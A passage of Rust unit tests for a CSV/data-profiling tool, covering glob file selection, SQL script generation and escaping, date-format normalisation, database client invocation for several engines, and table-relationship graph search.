    // patterns ending in fixed text.
    assert!(glob_match("sub/*", "sub/a.csv"));
    assert!(!glob_match("sub/*", "sub/a/b"));
    assert!(glob_match("*", "anything"));
    assert!(!glob_match("?", ""));
    // `?` is exactly one non-separator character.
    assert!(glob_match("file?.csv", "file1.csv"));
    assert!(!glob_match("file?.csv", "file12.csv"));
    assert!(!glob_match("file?.csv", "file/.csv"));
    // `**` crosses separators, including matching nothing at all.
    assert!(glob_match("build/**", "build/a/b/c.o"));
    assert!(glob_match("build/**", "build"));
    assert!(glob_match("**/target/**", "a/target/b/c"));
    assert!(!glob_match("a/**/b", "a/b/c"));
    // Literal text (including dots) matches itself only.
    assert!(glob_match("data.csv", "data.csv"));
    assert!(!glob_match("data.csv", "dataXcsv"));
    assert!(!glob_match("data.csv", "data.csv.bak"));
    // Empty pattern matches only empty text.
    assert!(glob_match("", ""));
    assert!(!glob_match("", "a.csv"));
}

#[test]
fn file_selected_combines_include_and_exclude() {
    use std::path::Path;
    let root = Path::new("/data");
    let csv = Path::new("/data/sub/a.csv");
    let pdf = Path::new("/data/sub/b.pdf");
    // No patterns: everything is selected.
    assert!(file_selected(root, csv, &[], &[]));
    // A pattern with no `/` also tries the bare filename.
    assert!(!file_selected(root, pdf, &[], &["*.pdf".to_string()]));
    assert!(file_selected(root, csv, &[], &["*.pdf".to_string()]));
    // `--include` is allow-listing: non-matches vanish silently.
    assert!(file_selected(root, csv, &["*.csv".to_string()], &[]));
    assert!(!file_selected(root, pdf, &["*.csv".to_string()], &[]));
    // Exclude wins over include on the same file.
    assert!(!file_selected(
        root,
        csv,
        &["*.csv".to_string()],
        &["sub/*".to_string()]
    ));
    // Directory-scoped patterns use the relative path.
    assert!(!file_selected(root, csv, &[], &["sub/**".to_string()]));
}

// --- --output-format sql ---

#[test]
fn sql_quote_ident_escapes_an_embedded_double_quote() {
    assert_eq!(sql_quote_ident("id"), "\"id\"");
    assert_eq!(sql_quote_ident("Order Details"), "\"Order Details\"");
    assert_eq!(sql_quote_ident("a\"b"), "\"a\"\"b\"");
}

#[test]
fn sql_column_type_maps_every_precise_grammar_type_to_a_bounded_varchar() {
    assert_eq!(sql_column_type("i64"), "BIGINT");
    assert_eq!(sql_column_type("f64"), "DOUBLE PRECISION");
    assert_eq!(sql_column_type("bool"), "BOOLEAN");
    assert_eq!(sql_column_type("NaiveDate / DateTime"), "TIMESTAMP");
    assert_eq!(sql_column_type("NaiveTime"), "TIME");
    assert_eq!(sql_column_type("UUID"), "VARCHAR(36)");
    assert_eq!(sql_column_type("IPv4"), "VARCHAR(15)");
    // Open-ended string types (no format-guaranteed maximum length)
    // fall back to TEXT rather than a truncating VARCHAR(n).
    assert_eq!(sql_column_type("String"), "TEXT");
    assert_eq!(sql_column_type("enum / category"), "TEXT");
    assert_eq!(sql_column_type("Email"), "TEXT");
    assert_eq!(sql_column_type("mixed(String: 1, i64: 2)"), "TEXT");
    assert_eq!(sql_column_type("Vec<String>"), "TEXT");
}

#[test]
fn sql_cast_expr_normalizes_every_recognized_bool_word_via_case_when() {
    let expr = sql_cast_expr("\"active\"", "bool");
    assert!(expr.starts_with("CASE WHEN"));
    assert!(expr.contains("'true', 't', 'yes', 'y', 'on', '1'"));
    assert!(expr.contains("'false', 'f', 'no', 'n', 'off', '0'"));
    assert!(expr.ends_with("ELSE NULL END"));
}

#[test]
fn sql_cast_expr_leaves_a_pooled_array_or_mixed_column_as_raw_text() {
    assert_eq!(sql_cast_expr("\"tags\"", "Vec<String>"), "\"tags\"");
    assert_eq!(sql_cast_expr("\"x\"", "mixed(String: 1, i64: 2)"), "\"x\"");
}

#[test]
fn sql_cast_expr_skips_cast_for_date_and_time_to_avoid_the_sqlite_truncation_bug() {
    // Regression test for a real bug found by actually running the
    // generated SQL against a real SQLite build: CAST(text AS
    // TIMESTAMP/TIME) resolves to NUMERIC affinity in SQLite (it has
    // no native temporal type), and SQLite's own CAST-to-NUMERIC
    // algorithm silently extracts a leading numeric prefix rather
    // than validating the whole string -
    // CAST('2024-01-15T09:00:00' AS TIMESTAMP) becomes the integer
    // 2024, not an error and not the original string. The fix is to
    // never emit an explicit CAST for these two ideal_types at all -
    // confirmed directly (not assumed) that a plain, uncast
    // assignment into a NUMERIC-affinity column instead uses
    // SQLite's safer "only convert a *complete* well-formed number"
    // rule, which correctly preserves a real date/time value intact.
    let date_expr = sql_cast_expr("\"d\"", "NaiveDate / DateTime");
    let time_expr = sql_cast_expr("\"t\"", "NaiveTime");
    assert!(!date_expr.contains("CAST"));
    assert!(!time_expr.contains("CAST"));
}

#[test]
fn sql_cast_expr_treats_a_missing_sentinel_as_null_not_a_fabricated_value() {
    // Regression test for a second real bug found the same way: a
    // literal "NA"/"null"/"-" staged as plain TEXT doesn't fail a
    // numeric CAST the way a human might expect - confirmed directly
    // on SQLite, CAST('NA' AS BIGINT) silently succeeds as 0, a
    // fabricated value indistinguishable from a genuine reading of
    // zero. sql_null_if_missing (mirroring is_missing_sentinel) has
    // to intercept this before the CAST runs.
    let expr = sql_cast_expr("\"age\"", "i64");
    assert!(expr.contains("CAST("));
    for sentinel in MISSING_SENTINELS {
        assert!(
            expr.contains(&format!("'{sentinel}'")),
            "missing sentinel {sentinel:?} not present in generated CAST expression"
        );
    }
}

#[test]
fn render_sql_staging_produces_a_staging_table_a_typed_table_and_a_cast_insert() {
    let profiles = vec![
        ColumnProfile {
            name: "id".to_string(),
            current_type: "i64".to_string(),
            ideal_type: "i64".to_string(),
            description: String::new(),
            missing_pct: 0.0,
            sample_values: vec!["1".to_string()],
            notes: String::new(),
            row_count: 1,
            numeric_stats: None,
            content: None,
            references: Vec::new(),
            value_sketch: None,
            temporal_format: None,
        },
        ColumnProfile {
            name: "email".to_string(),
            current_type: "String".to_string(),
            ideal_type: "Email".to_string(),
            description: String::new(),
            missing_pct: 12.5,
            sample_values: vec!["a@example.com".to_string()],
            notes: "matches email address format".to_string(),
            row_count: 1,
            numeric_stats: None,
            content: None,
            references: Vec::new(),
            value_sketch: None,
            temporal_format: None,
        },
    ];
    let mut tables = BTreeMap::new();
    tables.insert("people".to_string(), profiles);

    let mut buf: Vec<u8> = Vec::new();
    render_sql_staging("people.csv", &InputFormat::Csv, &tables, &mut buf).unwrap();
    let sql = String::from_utf8(buf).unwrap();

    assert!(sql.contains("CREATE TABLE \"people_staging\""));
    assert!(sql.contains("CREATE TABLE \"people\""));
    assert!(sql.contains("\"id\" BIGINT NOT NULL"));
    // A nullable column (missing_pct > 0) gets no NOT NULL, the same
    // signal json_schema_property already uses for its own ["type",
    // "null"] union.
    assert!(!sql.contains("\"email\" TEXT NOT NULL"));
    assert!(sql.contains("\"email\" TEXT\n") || sql.contains("\"email\" TEXT,"));
    assert!(sql.contains("INSERT INTO \"people\""));
    assert!(sql.contains("FROM \"people_staging\""));
    // DuckDB's own read_csv_auto is one of the disclosed per-engine
    // load commands for csv/tsv.
    assert!(sql.contains("read_csv_auto('people.csv'"));
}

#[test]
fn sql_literal_for_value_maps_a_missing_sentinel_to_a_bare_null() {
    for sentinel in ["", "NA", "n/a", "NULL", "-", "unknown", "  "] {
        assert_eq!(sql_literal_for_value(sentinel, "i64"), "NULL");
        assert_eq!(sql_literal_for_value(sentinel, "String"), "NULL");
    }
}

#[test]
fn sql_literal_for_value_quotes_a_non_finite_float_instead_of_a_bare_token() {
    // Regression test for a real bug found by piping generated SQL
    // into a real sqlite3 build: a bare, unquoted `inf`/`-inf`/`nan`
    // token is not valid SQL numeric-literal syntax at all - SQLite
    // parses it as an unquoted identifier and fails outright ("no
    // such column: inf"). Falling back to a quoted string keeps the
    // script syntactically valid on every engine.
    // "nan" is deliberately not tested here - it's already one of
    // this project's own MISSING_SENTINELS tokens (matching pandas'
    // own default), so it resolves to NULL before ever reaching the
    // f64 branch at all, the same as it's excluded from typing
    // entirely in the real CSV reader's own Pass 1.
    assert_eq!(sql_literal_for_value("Infinity", "f64"), "'Infinity'");
    assert_eq!(sql_literal_for_value("-inf", "f64"), "'-inf'");
    // An ordinary finite float is untouched (still unquoted).
    assert_eq!(sql_literal_for_value("120.50", "f64"), "120.50");
}

#[test]
fn sql_string_literal_strips_an_embedded_nul_byte() {
    // Regression test for a real bug found the same way: a genuine
    // NUL byte embedded in a value corrupted the rest of a real
    // sqlite3 CLI run when piped straight into it - a property of a
    // .sql script being plain text, not an engine-specific quirk.
    assert_eq!(sql_string_literal("Alice\0"), "'Alice'");
    assert_eq!(sql_string_literal("a\0b\0c"), "'abc'");
}

#[test]
fn normalize_temporal_rewrites_every_detected_shape_as_an_iso_literal() {
    let cases = [
        ("15/01/2024", "%d/%m/%Y", "2024-01-15"),
        ("01/02/2024", "%d/%m/%Y", "2024-02-01"),
        ("01/02/2024", "%m/%d/%Y", "2024-01-02"),
        ("15/01/24", "%d/%m/%y", "2024-01-15"),
        ("January 5, 2024", "%B %d, %Y", "2024-01-05"),
        ("5 Jan 2024", "%d %b %Y", "2024-01-05"),
        ("20240115", "%Y%m%d", "2024-01-15"),
        (
            "01/15/2024 10:00:00 PM",
            "%m/%d/%Y %I:%M:%S %p",
            "2024-01-15 22:00:00",
        ),
        (
            "12/31/2024 12:05:09 AM",
            "%m/%d/%Y %I:%M:%S %p",
            "2024-12-31 00:05:09",
        ),
        (
            "12/31/2024 12:05:09 PM",
            "%m/%d/%Y %I:%M:%S %p",
            "2024-12-31 12:05:09",
        ),
        ("2024-01-15T09:00", "%Y-%m-%dT%H:%M", "2024-01-15 09:00:00"),
        (
            "2024-01-15T09:00:00.25+02:00",
            "%Y-%m-%dT%H:%M:%S%.f%z",
            "2024-01-15 09:00:00.25",
        ),
        (
            "2024-01-15T09:00:00Z",
            "%Y-%m-%dT%H:%M:%S%.fZ",
            "2024-01-15 09:00:00",
        ),
        (
            "Mon, 15 Jan 2024 10:00:00 GMT",
            "%a, %d %b %Y %H:%M:%S GMT",
            "2024-01-15 10:00:00",
        ),
        ("20240115T100000Z", "%Y%m%dT%H%M%SZ", "2024-01-15 10:00:00"),
        (
            "15/Jan/2024:10:00:00 +0000",
            "%d/%b/%Y:%H:%M:%S %z",
            "2024-01-15 10:00:00",
        ),
        ("2:30 PM", "%I:%M %p", "14:30:00"),
        ("14:30", "%H:%M", "14:30:00"),
        ("09:00:00.5", "%H:%M:%S%.f", "09:00:00.5"),
    ];
    for (value, fmt, expected) in cases {
        assert_eq!(
            normalize_temporal(value, fmt).as_deref(),
            Some(expected),
            "{value:?} as {fmt:?}"
        );
    }
    // Doesn't match, or names no real date: the caller keeps the text.
    assert_eq!(normalize_temporal("2024-01-15", "%d/%m/%Y"), None);
    assert_eq!(normalize_temporal("31/02/2024", "%d/%m/%Y"), None);
    assert_eq!(normalize_temporal("0000-01-01", "%Y-%m-%d"), None);
}

/// The same text is a different date under a different format - the
/// reason the column's resolved format has to be carried to SQL
/// generation rather than re-guessed per value.
#[test]
fn a_column_profile_records_the_date_format_its_values_resolved_to() {
    let profile = |values: &[&str]| {
        let mut acc = IdealTypeAccumulator::new();
        for v in values {
            acc.push(v);
        }
        acc.finish_with_temporal("String")
    };
    // 25 can only be a day, so this column is day-first even though
    // `01/02/2024` alone would read month-first.
    let (ideal, _, fmt) = profile(&["01/02/2024", "25/01/2024"]);
    assert_eq!(ideal, "NaiveDate / DateTime");
    assert_eq!(fmt, Some("%d/%m/%Y"));
    let (_, _, fmt) = profile(&["01/02/2024", "01/25/2024"]);
    assert_eq!(fmt, Some("%m/%d/%Y"));
    let (ideal, _, fmt) = profile(&["14:30", "09:00"]);
    assert_eq!(ideal, "NaiveTime");
    assert_eq!(fmt, Some("%H:%M"));
    // Anything that isn't a date/time carries no format.
    let (ideal, _, fmt) = profile(&["alpha", "beta"]);
    assert_eq!((ideal.as_str(), fmt), ("String", None));
}

#[test]
fn sql_fit_identifier_trims_pads_and_shortens_only_what_needs_it() {
    assert_eq!(sql_fit_identifier("id"), "id");
    assert_eq!(sql_fit_identifier(" id "), " id");
    assert_eq!(sql_fit_identifier("   "), "column");
    assert_eq!(sql_fit_identifier(""), "column");
    let exactly = "a".repeat(SQL_IDENTIFIER_MAX_BYTES);
    assert_eq!(sql_fit_identifier(&exactly), exactly);
    // Two long names sharing a long prefix stay distinct, within the
    // limit, and identical input always gives identical output.
    let a = format!("{}_one", "x".repeat(80));
    let b = format!("{}_two", "x".repeat(80));
    let (fa, fb) = (sql_fit_identifier(&a), sql_fit_identifier(&b));
    assert!(fa.len() <= SQL_IDENTIFIER_MAX_BYTES && fb.len() <= SQL_IDENTIFIER_MAX_BYTES);
    assert_ne!(fa, fb);
    assert_eq!(fa, sql_fit_identifier(&a));
    // Never cuts a multi-byte character in half.
    let wide = "é".repeat(60);
    let fitted = sql_fit_identifier(&wide);
    assert!(fitted.len() <= SQL_IDENTIFIER_MAX_BYTES);
    assert!(fitted.starts_with('é'));
}

#[test]
fn server_database_names_are_legal_unique_and_stable() {
    let names = |prefix: &str, paths: &[&str]| {
        let paths: Vec<String> = paths.iter().map(|p| p.to_string()).collect();
        server_database_names(prefix, &paths)
    };
    assert_eq!(
        names("", &["data.csv", "data.json", "2024/Sales Q1.csv"]),
        ["data_csv", "data_json", "2024_sales_q1_csv"]
    );
    assert_eq!(names("Ware-House", &["a.csv"]), ["ware_house_a_csv"]);
    // Different paths that slug to the same name are told apart, in
    // order, and a rerun gives the same answer.
    let clash = ["a/b.csv", "a_b.csv", "a b.csv"];
    assert_eq!(names("", &clash), ["a_b_csv", "a_b_csv_2", "a_b_csv_3"]);
    assert_eq!(names("", &clash), names("", &clash));
    // Nothing to slug at all still gets a name.
    assert_eq!(names("", &["...", "---"]), ["db", "db_2"]);
    // Over 63 bytes: cut with a hash, two long names sharing a prefix
    // stay different, and every name stays within the limit.
    let long = |tail: &str| format!("{}/{tail}.csv", "d".repeat(70));
    let (l1, l2) = (long("one"), long("two"));
    let out = names("pre", &[l1.as_str(), l2.as_str()]);
    assert!(out.iter().all(|n| n.len() <= SQL_IDENTIFIER_MAX_BYTES));
    assert_ne!(out[0], out[1]);
    assert!(out[0].starts_with("pre_dddd"));
    assert!(out.iter().all(|n| {
        n.chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_')
    }));
}

#[test]
fn sql_unique_column_names_disambiguates_a_duplicate_or_blank_header() {
    let profiles = |names: &[&str]| -> Vec<ColumnProfile> {
        names
            .iter()
            .map(|n| ColumnProfile {
                name: n.to_string(),
                current_type: "String".to_string(),
                ideal_type: "String".to_string(),
                description: String::new(),
                missing_pct: 0.0,
                sample_values: vec![],
                notes: String::new(),
                row_count: 1,
                numeric_stats: None,
                content: None,
                references: Vec::new(),
                value_sketch: None,
                temporal_format: None,
            })
            .collect()
    };
    // Regression test for a real bug found by piping generated SQL
    // into a real sqlite3 build: a repeated CSV header column
    // ("id,name,name,age") produced two identically-named columns in
    // one CREATE TABLE - "duplicate column name: name".
    assert_eq!(
        sql_unique_column_names(&profiles(&["id", "name", "name", "age"])),
        vec!["id", "name", "name_2", "age"]
    );
    // A blank header cell (found via a real preamble-detection
    // fixture) gets a real, non-empty placeholder name instead of an
    // empty SQL identifier.
    assert_eq!(
        sql_unique_column_names(&profiles(&["a", "", ""])),
        vec!["a", "column", "column_2"]
    );
}

#[test]
fn sql_literal_for_value_decodes_a_base_prefixed_int_literal_to_decimal() {
    // Regression test for a real bug found by eyeballing generated
    // SQL against a real `hex_value` column: ideal_type "i64" doesn't
    // always mean the raw text is already a plain ANSI decimal
    // numeral - parse_prefixed_int is the one grammar check that
    // resolves to "i64" from a "0x"/"0b"/"0o"-prefixed literal, which
    // isn't a numeric literal every SQL engine accepts unquoted.
    assert_eq!(sql_literal_for_value("0x1A", "i64"), "26");
    assert_eq!(sql_literal_for_value("0xFF", "i64"), "255");
    assert_eq!(sql_literal_for_value("0b1010", "i64"), "10");
    assert_eq!(sql_literal_for_value("0o17", "i64"), "15");
    // An ordinary plain decimal integer is untouched.
    assert_eq!(sql_literal_for_value("42", "i64"), "42");
}

#[test]
fn sql_literal_for_value_strips_currency_and_thousands_separators() {
    assert_eq!(sql_literal_for_value("$1,234.56", "f64"), "1234.56");
    assert_eq!(sql_literal_for_value("(45.00)", "f64"), "-45.00");
}

#[test]
fn sql_literal_for_value_maps_every_is_bool_word_spelling_to_true_or_false() {
    for word in ["true", "TRUE", "yes", "Y", "on"] {
        assert_eq!(sql_literal_for_value(word, "bool"), "TRUE");
    }
    for word in ["false", "FALSE", "no", "N", "off"] {
        assert_eq!(sql_literal_for_value(word, "bool"), "FALSE");
    }
}

#[test]
fn sql_literal_for_value_quotes_a_date_time_value_as_plain_text_with_no_cast() {
    // Inline mode never emits a CAST at all for date/time values (see
    // this project's own real, confirmed SQLite CAST-to-NUMERIC-
    // affinity truncation bug for --sql-mode staging) - a literal
    // constant assigned straight into a TIMESTAMP/TIME column is
    // safe, so the value is just a plain quoted string here.
    assert_eq!(
        sql_literal_for_value("2024-01-15T09:00:00Z", "NaiveDate / DateTime"),
        "'2024-01-15T09:00:00Z'"
    );
    assert_eq!(sql_literal_for_value("it's fine", "String"), "'it''s fine'");
}

#[test]
fn render_sql_inline_flat_embeds_literal_insert_data_with_no_staging_table() {
    let profiles = vec![
        ColumnProfile {
            name: "id".to_string(),
            current_type: "i64".to_string(),
            ideal_type: "i64".to_string(),
            description: String::new(),
            missing_pct: 0.0,
            sample_values: vec!["1".to_string()],
            notes: String::new(),
            row_count: 2,
            numeric_stats: None,
            content: None,
            references: Vec::new(),
            value_sketch: None,
            temporal_format: None,
        },
        ColumnProfile {
            name: "email".to_string(),
            current_type: "String".to_string(),
            ideal_type: "Email".to_string(),
            description: String::new(),
            missing_pct: 50.0,
            sample_values: vec!["a@example.com".to_string()],
            notes: "matches email address format".to_string(),
            row_count: 2,
            numeric_stats: None,
            content: None,
            references: Vec::new(),
            value_sketch: None,
            temporal_format: None,
        },
    ];
    let dir = std::env::temp_dir().join(format!(
        "sniff-rs-sql-inline-unit-test-{}",
        std::process::id()
    ));
    fs::create_dir_all(&dir).unwrap();
    let csv_path = dir.join("people.csv");
    fs::write(&csv_path, "id,email\n1,a@example.com\n2,NA\n").unwrap();

    let args = Args::parse_from(&["people.csv".to_string()]).unwrap();
    let mut buf: Vec<u8> = Vec::new();
    render_sql_inline_flat(
        "people.csv",
        "people",
        &profiles,
        &InputFormat::Csv,
        &csv_path,
        0,
        &args,
        &mut buf,
        true,
    )
    .unwrap();
    fs::remove_dir_all(&dir).ok();
    let sql = String::from_utf8(buf).unwrap();

    // The header comment itself mentions "--sql-mode staging" as an
    // alternative for large files, so check for the absence of an
    // actual staging *table*, not the bare word.
    assert!(!sql.contains("CREATE TABLE \"people_staging\""));
    assert!(!sql.contains("CAST("));
    assert!(sql.contains("CREATE TABLE \"people\""));
    assert!(sql.contains("\"id\" BIGINT NOT NULL"));
    assert!(sql.contains("\"email\" TEXT"));
    assert!(!sql.contains("\"email\" TEXT NOT NULL"));
    assert!(sql.contains("(1, 'a@example.com')"));
    assert!(sql.contains("(2, NULL)"));
}

#[test]
fn render_sql_inline_flat_never_writes_a_trailing_blank_line() {
    // Regression test for the streaming-sink rewrite: the old
    // String-returning version trimmed trailing newlines post-hoc
    // (`sql.truncate(sql.trim_end_matches('\n')...)`), which can't
    // work against a sink already written to - the fix has to never
    // write the trailing blank line in the first place (see
    // InlineRowSink::separator_written's own doc comment).
    let profiles = vec![ColumnProfile {
        name: "id".to_string(),
        current_type: "i64".to_string(),
        ideal_type: "i64".to_string(),
        description: String::new(),
        missing_pct: 0.0,
        sample_values: vec!["1".to_string()],
        notes: String::new(),
        row_count: 1,
        numeric_stats: None,
        content: None,
        references: Vec::new(),
        value_sketch: None,
        temporal_format: None,
    }];
    let dir = std::env::temp_dir().join(format!(
        "sniff-rs-sql-inline-trailing-newline-test-{}",
        std::process::id()
    ));
    fs::create_dir_all(&dir).unwrap();
    let csv_path = dir.join("t.csv");
    let args = Args::parse_from(&["t.csv".to_string()]).unwrap();

    // Zero data rows - flush_batch's own lazy separator must never
    // fire, so the script ends right after "CREATE TABLE ... );".
    fs::write(&csv_path, "id\n").unwrap();
    let mut buf: Vec<u8> = Vec::new();
    render_sql_inline_flat(
        "t.csv",
        "t",
        &profiles,
        &InputFormat::Csv,
        &csv_path,
        0,
        &args,
        &mut buf,
        true,
    )
    .unwrap();
    let sql = String::from_utf8(buf).unwrap();
    assert!(sql.ends_with(");\n"));
    assert!(!sql.ends_with(");\n\n"));

    // One data row - the lazy separator fires exactly once, still no
    // trailing blank line after the one INSERT statement.
    fs::write(&csv_path, "id\n1\n").unwrap();
    let mut buf: Vec<u8> = Vec::new();
    render_sql_inline_flat(
        "t.csv",
        "t",
        &profiles,
        &InputFormat::Csv,
        &csv_path,
        0,
        &args,
        &mut buf,
        true,
    )
    .unwrap();
    let sql = String::from_utf8(buf).unwrap();
    fs::remove_dir_all(&dir).ok();
    assert!(sql.ends_with(";\n"));
    assert!(!sql.ends_with(";\n\n"));
    assert!(sql.contains(");\n\nINSERT INTO"));
}

#[test]
fn load_target_parse_accepts_the_engine_colon_target_form() {
    let t = LoadTarget::parse("sqlite:mydb.db").unwrap();
    assert!(matches!(t.engine, LoadEngine::Sqlite));
    assert_eq!(t.target, "mydb.db");
    assert_eq!(t.engine.command_name(), "sqlite3");

    let t = LoadTarget::parse("postgres:mydb").unwrap();
    assert!(matches!(t.engine, LoadEngine::Postgres));
    assert_eq!(t.engine.command_name(), "psql");

    let t = LoadTarget::parse("DuckDB:mydb.duckdb").unwrap();
    assert!(matches!(t.engine, LoadEngine::DuckDb));
}

#[test]
fn load_target_parse_infers_the_engine_from_a_full_connection_uri() {
    // A naive split on the first ':' would mangle this into engine
    // "postgresql" and a broken target "//user@host/db" with the
    // scheme itself lost - the whole URI must be detected and passed
    // through verbatim instead.
    let t = LoadTarget::parse("postgresql://user@host/db").unwrap();
    assert!(matches!(t.engine, LoadEngine::Postgres));
    assert_eq!(t.target, "postgresql://user@host/db");
}

#[test]
fn load_target_parse_rejects_a_missing_colon_an_empty_target_or_an_unknown_engine() {
    assert!(LoadTarget::parse("bogus").is_err());
    assert!(LoadTarget::parse("sqlite:").is_err());
    assert!(LoadTarget::parse("oracle:mydb").is_err());
}

fn command_args(t: &LoadTarget) -> Vec<String> {
    t.command()
        .get_args()
        .map(|a| a.to_string_lossy().into_owned())
        .collect()
}

/// `psql` is the one engine that prompts for a password on its own
/// (`-w` turns that into an error), ignores `~/.psqlrc` only with
/// `-X`, and exits 0 after a failed statement unless told
/// `ON_ERROR_STOP` - all three are what make a piped load either
/// finish or fail loudly. See `LoadEngine::fixed_args`.
#[test]
fn postgres_is_spawned_non_interactive_and_stops_on_the_first_error() {
    let args = command_args(&LoadTarget::parse("postgres:mydb").unwrap());
    assert_eq!(args, ["-X", "-w", "-v", "ON_ERROR_STOP=1", "mydb"]);
    assert_eq!(
        command_args(&LoadTarget::parse("sqlite:x.db").unwrap()),
        ["-bail", "x.db"]
    );
    assert_eq!(
        command_args(&LoadTarget::parse("duckdb:x.duckdb").unwrap()),
        ["x.duckdb"]
    );
}

#[test]
fn a_mysql_uri_is_unpacked_into_client_flags_with_the_password_in_the_environment() {
    let t = LoadTarget::parse("mysql://bob:p%40ss@db.example:3307/shop").unwrap();
    let cmd = t.command();
    let args: Vec<String> = cmd
        .get_args()
        .map(|a| a.to_string_lossy().into_owned())
        .collect();
    assert!(args[0].starts_with("--init-command=SET SESSION sql_mode"));
    assert!(args[0].contains("ANSI_QUOTES,NO_BACKSLASH_ESCAPES"));
    assert_eq!(
        &args[1..],
        [
            "--user=bob",
            "--host=db.example",
            "--protocol=TCP",
            "--port=3307",
            "shop"
        ]
    );
    let pwd = cmd
        .get_envs()
        .find(|(k, _)| *k == "MYSQL_PWD")
        .and_then(|(_, v)| v)
        .map(|v| v.to_string_lossy().into_owned());
    assert_eq!(
        pwd.as_deref(),
        Some("p@ss"),
        "the password must never be in argv"
    );
    assert!(
        !args
            .iter()
            .any(|a| a.contains("p@ss") || a.contains("p%40ss"))
    );
}

#[test]
fn a_plain_mysql_name_is_the_database_and_an_empty_one_selects_none() {
    let named = command_args(&LoadTarget::parse("mysql:shop").unwrap());
    assert_eq!(named.last().map(String::as_str), Some("shop"));
    let admin = command_args(&LoadTarget::parse("mysql:shop").unwrap().admin());
    assert_eq!(
        admin.len(),
        1,
        "only --init-command, no database: {admin:?}"
    );
}

#[test]
fn for_database_repoints_a_uri_a_conninfo_string_or_a_plain_name() {
    let pg = |s: &str| LoadTarget::parse(s).unwrap();
    assert_eq!(
        pg("postgresql://u:pw@h:5432/prefix?sslmode=require")
            .for_database("new_db")
            .target,
        "postgresql://u:pw@h:5432/new_db?sslmode=require"
    );
    assert_eq!(
        pg("postgresql://h").for_database("d").target,
        "postgresql://h/d"
    );
    assert_eq!(
        pg("postgres:host=h dbname=old user=u")
            .for_database("d")
            .target,
        "host=h user=u dbname=d"
    );
    assert_eq!(pg("postgres:old").for_database("d").target, "d");
    assert_eq!(
        pg("postgres:host=h").admin().target,
        "host=h dbname=postgres"
    );
    assert_eq!(
        pg("postgresql://h/prefix").admin().target,
        "postgresql://h/postgres"
    );
    assert_eq!(pg("postgresql://h/pre%5Ffix").database_prefix(), "pre_fix");
    assert_eq!(pg("postgres:host=h dbname=pre").database_prefix(), "pre");
    assert_eq!(pg("postgres:pre").database_prefix(), "pre");
}

// `TableGraph` unit tests (see also the `relationships_*` tests above
// for the edge-detection tiers this graph is built from). Graphs are
// assembled through the real `build_table_graph`, never hand-wired
// adjacency, so these prove the whole pipeline from profiles to hops.
fn graph_tables(entries: &[(&str, Vec<ColumnProfile>)]) -> TableGraph {
    build_table_graph(&rel_tables(entries))
}

fn hop_tables<'a>(graph: &'a TableGraph, hops: &[usize]) -> Vec<(&'a str, &'a str)> {
    hops.iter()
        .map(|i| {
            let rel = &graph.relationships[*i];
            (rel.from_table.as_str(), rel.to_table.as_str())
        })
        .collect()
}

#[test]
fn graph_bfs_finds_a_two_hop_path_through_a_link_table() {
    let graph = graph_tables(&[
        ("authors", vec![rel_col("author_id", "i64", &["1", "2"])]),
        (
            "books",
            vec![
                rel_col("author_id", "i64", &["1"]),
                rel_col("publisher_id", "i64", &["9"]),
            ],
        ),
        ("publishers", vec![rel_col("publisher_id", "i64", &["9"])]),
    ]);
    let hops = shortest_path(&graph, "authors", "publishers").expect("chain should connect");
    assert_eq!(hops.len(), 2);
    assert_eq!(
        hop_tables(&graph, &hops),
        vec![("authors", "books"), ("books", "publishers")]
    );
}

#[test]
fn graph_bfs_prefers_fewer_hops_over_stronger_links() {
    // A direct inferred edge still beats a two-hop extracted chain:
    // fewer joins is the primary objective, confidence only breaks
    // ties between equal-length routes.
    let graph = graph_tables(&[
        (
            "authors",
            vec![
                rel_col("author_id", "i64", &["1", "2"]),
                rel_col("contact_email", "Email", &["a@x.example"]),
            ],
        ),
        (
            "books",
            vec![
                rel_col("author_id", "i64", &["1"]),
                rel_col("publisher_id", "i64", &["9"]),
            ],
        ),
        (
            "publishers",
            vec![
                rel_col("publisher_id", "i64", &["9"]),
                rel_col("contact", "Email", &["b@y.example"]),
            ],
        ),
    ]);
    let hops = shortest_path(&graph, "authors", "publishers").expect("direct inferred edge exists");
    assert_eq!(hops.len(), 1);
    assert_eq!(
        graph.relationships[hops[0]].confidence,
        Confidence::Probable
    );
}

#[test]
fn graph_bfs_prefers_the_named_key_among_parallel_edges() {
    // Two tables sharing both a measured `batch_id` link and a guessed
    // UUID-domain link: the reported hop must be the measured one,
    // not the alphabetically-first column. (Not `id`/`id`: two
    // tables' own surrogate keys are not a join - see
    // `is_surrogate_key_name`.)
    let graph = graph_tables(&[
        (
            "a",
            vec![
                rel_col("batch_id", "i64", &["1"]),
                rel_col("u1", "UUID", &["aaa"]),
            ],
        ),
        (
            "b",
            vec![
                rel_col("batch_id", "i64", &["1"]),
                rel_col("u2", "UUID", &["bbb"]),
            ],
        ),
    ]);
    let hops = shortest_path(&graph, "a", "b").expect("a-b should connect");
    assert_eq!(hops.len(), 1);
    let rel = &graph.relationships[hops[0]];
    assert_eq!(rel.confidence, Confidence::Probable);
    assert_eq!(
        (rel.from_column.as_str(), rel.to_column.as_str()),
        ("batch_id", "batch_id")
    );
}

#[test]
fn graph_hop_alternatives_list_unchosen_parallel_edges() {
    // users <-> orders share two links (region_code exact, id fk-pattern):
    // the hop reports one, alternatives the other, and a lone edge
    // reports none.
    let graph = graph_tables(&[
        (
            "users",
            vec![
                rel_col("id", "i64", &["1"]),
                rel_col("region_code", "String", &["n"]),
            ],
        ),
        (
            "orders",
            vec![
                rel_col("region_code", "String", &["n"]),
                rel_col("user_id", "i64", &["1"]),
            ],
        ),
        ("audit", vec![rel_col("note", "String", &["x"])]),
    ]);
    let hops = shortest_path(&graph, "users", "orders").expect("edge exists");
    assert_eq!(hops.len(), 1);
    let alternates = hop_alternatives(&graph, hops[0]);
    assert_eq!(alternates.len(), 1);
    let alt = &graph.relationships[alternates[0]];
    let chosen = &graph.relationships[hops[0]];
    assert_ne!(
        (alt.from_column.as_str(), alt.to_column.as_str()),
        (chosen.from_column.as_str(), chosen.to_column.as_str())
    );
}

#[test]
fn relationships_blank_column_names_never_link() {
    // Two tables whose blank header columns share samples: without
    // the empty-name guard every blank would "exactly match" every
    // other blank into a spurious extracted edge.
    let tables = rel_tables(&[
        ("a", vec![rel_col("", "i64", &["0", "1"])]),
        ("b", vec![rel_col("", "i64", &["0", "1"])]),
    ]);
    assert!(detect_relationships(&tables).is_empty());
}

#[test]
fn graph_disconnected_or_unknown_tables_yield_no_path() {
    let graph = graph_tables(&[
        ("a", vec![rel_col("id", "i64", &["1"])]),
        ("b", vec![rel_col("id", "i64", &["1"])]),
